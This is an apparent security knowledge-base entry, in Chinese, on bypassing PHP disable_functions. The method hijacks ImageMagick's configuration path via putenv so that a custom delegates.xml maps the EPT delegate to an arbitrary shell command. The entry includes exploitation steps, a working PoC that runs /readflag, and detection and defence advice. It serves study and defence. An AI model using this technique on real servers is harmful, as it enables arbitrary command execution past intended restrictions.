---
id: web-php-rce-disable-functions-imagick-magick-configure-path-delegates-rce
title: PHP disable_functions 绕过：putenv(MAGICK_CONFIGURE_PATH) 指向自定义 delegates.xml，把 EPT(ps:alpha) delegate 的 command 换成任意命令
type: scenario
domain: web
path: web/php/rce
technique: imagick-magick-configure-path-delegates-xml-command
tags:
- php
- rce
- disable-functions
- putenv
- imagick
- imagemagick
- delegates
- magick-configure-path
- ept
- bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-17'
verification:
  verified_by: V1341
  verified_at: '2026-12-17T01:47:06+08:00'
  notes: 已对照原文全文与六张图片核对：QuickStart 配置搜索顺序、delegates.xml 语法、EPT 对应 ps:alpha delegate、自定义 command 与 putenv(MAGICK_CONFIGURE_PATH) PoC 均与原文一致
url: /docs/web/php/rce/web-php-rce-disable-functions-imagick-magick-configure-path-delegates-rce/
draft: false
kb_aliases:
- MAGICK_CONFIGURE_PATH 注入
- delegates.xml 命令执行
- ImageMagick 配置劫持
- ps:alpha delegate
- Imagick 自定义 delegate
- disable_functions ImageMagick delegate
---

## 一句话结论

ImageMagick 按 `$MAGICK_CONFIGURE_PATH` → `$MAGICK_HOME/etc/ImageMagick` → … 的顺序搜索配置；用 `putenv('MAGICK_CONFIGURE_PATH=/tmp/<dir>')` 让它在攻击者目录加载自定义 `delegates.xml`，其中 `<delegate decode="ps:alpha" command="sh -c &quot;<cmd>&quot;"/>` 定义了 EPT 格式的处理命令，`new Imagick('1.ept')` 时 ImageMagick 直接执行该命令，绕过 disable_functions。

## 原理

- ImageMagick 的配置来自外部文件（colors.xml、delegates.xml 等），官方 QuickStart 给出的加载顺序：`$MAGICK_CONFIGURE_PATH` 最优先，其次 `$MAGICK_HOME/etc/ImageMagick`、`$MAGICK_HOME/share/ImageMagick-7.0.2/config`、`$HOME/.config/ImageMagick/`、`<client path>/etc/ImageMagick/`、`<current directory>/`。
- `delegates.xml` 定义各文件格式对应的系统命令，例如 `<delegate decode="bpg" command="&quot;bpgdec&quot; -b 16 -o &quot;%o.png&quot; &quot;%i&quot;; /bin/mv ..."/>`。
- EPT 文件在 ImageMagick 里对应的格式是 `ps:alpha`；在自定义 `delegates.xml` 中给 `decode="ps:alpha"` 配一条 `command="sh -c &quot;/readflag > ...&quot;"`，把它放进 `putenv('MAGICK_CONFIGURE_PATH=...')` 指向的目录。
- 之后 `new Imagick('<dir>/1.ept')`：ImageMagick 处理 EPT 时查找 `ps:alpha` 的 delegate，直接执行配置里的命令——命令由 ImageMagick 进程（或其子 shell）执行，与 PHP 的 disable_functions 无关。
- 前提与其它 ImageMagick 方案相同：php-imagick 已装，policy.xml 未禁 EPT（ps:alpha）与 delegate，能把文件写到可读目录，`putenv` 未被禁用。

## 触发条件

- 已有 PHP 代码执行；`putenv` 未被禁用。
- php-imagick 已装；ImageMagick 会读取 `$MAGICK_CONFIGURE_PATH` 下的配置（默认行为，且该路径优先级最高）。
- 能写 `delegates.xml` 与一个 EPT 文件到 open_basedir 允许的目录。
- policy.xml 未禁 EPT（ps:alpha）delegate。

## 利用步骤

1. 准备 EPT 文件（`convert 1.png ept:1.ept`）和自定义 `delegates.xml`。
2. 通过后门把两者写入同一目录。
3. `putenv('MAGICK_CONFIGURE_PATH=/tmp/<dir>'); $img = new Imagick('/tmp/<dir>/1.ept');`
4. 读命令输出文件（如 flag.txt）。

## PoC

自定义 `delegates.xml`：

```xml
<delegatemap>
  <delegate decode="ps:alpha" command="sh -c &quot;/readflag > /tmp/<dir>/flag.txt&quot;"/>
</delegatemap>
```

```php
putenv('MAGICK_CONFIGURE_PATH=/tmp/<dir>');
$img = new Imagick('/tmp/<dir>/1.ept');
```

原文未在本库环境复跑。

## 变体与关联

- 同一触发点其他 putenv 用法：[[web-php-rce-disable-functions-imagick-ept-ghostscript-ldpreload-fflush]]、[[web-php-rce-disable-functions-imagick-ept-putenv-path-gs-hijack]]。
- ImageMagick delegate 命令注入的经典 CVE：[[web-php-rce-imagemagick-cve-2016-3714-mvg-command-injection]]。
- 边界：`putenv` 被禁、policy.xml 禁 EPT/delegate、配置路径被硬编码覆盖时失效。

## 检测与防御

- 禁用 `putenv`；policy.xml 对 delegate 做限制（`<policy domain="delegate" rights="none" pattern="*"/>` 或精确白名单）。
- 检测：进程环境 `MAGICK_CONFIGURE_PATH` 被设置；ImageMagick 加载了 /tmp 下的 delegates.xml；请求后出现 `sh -c` 子进程。
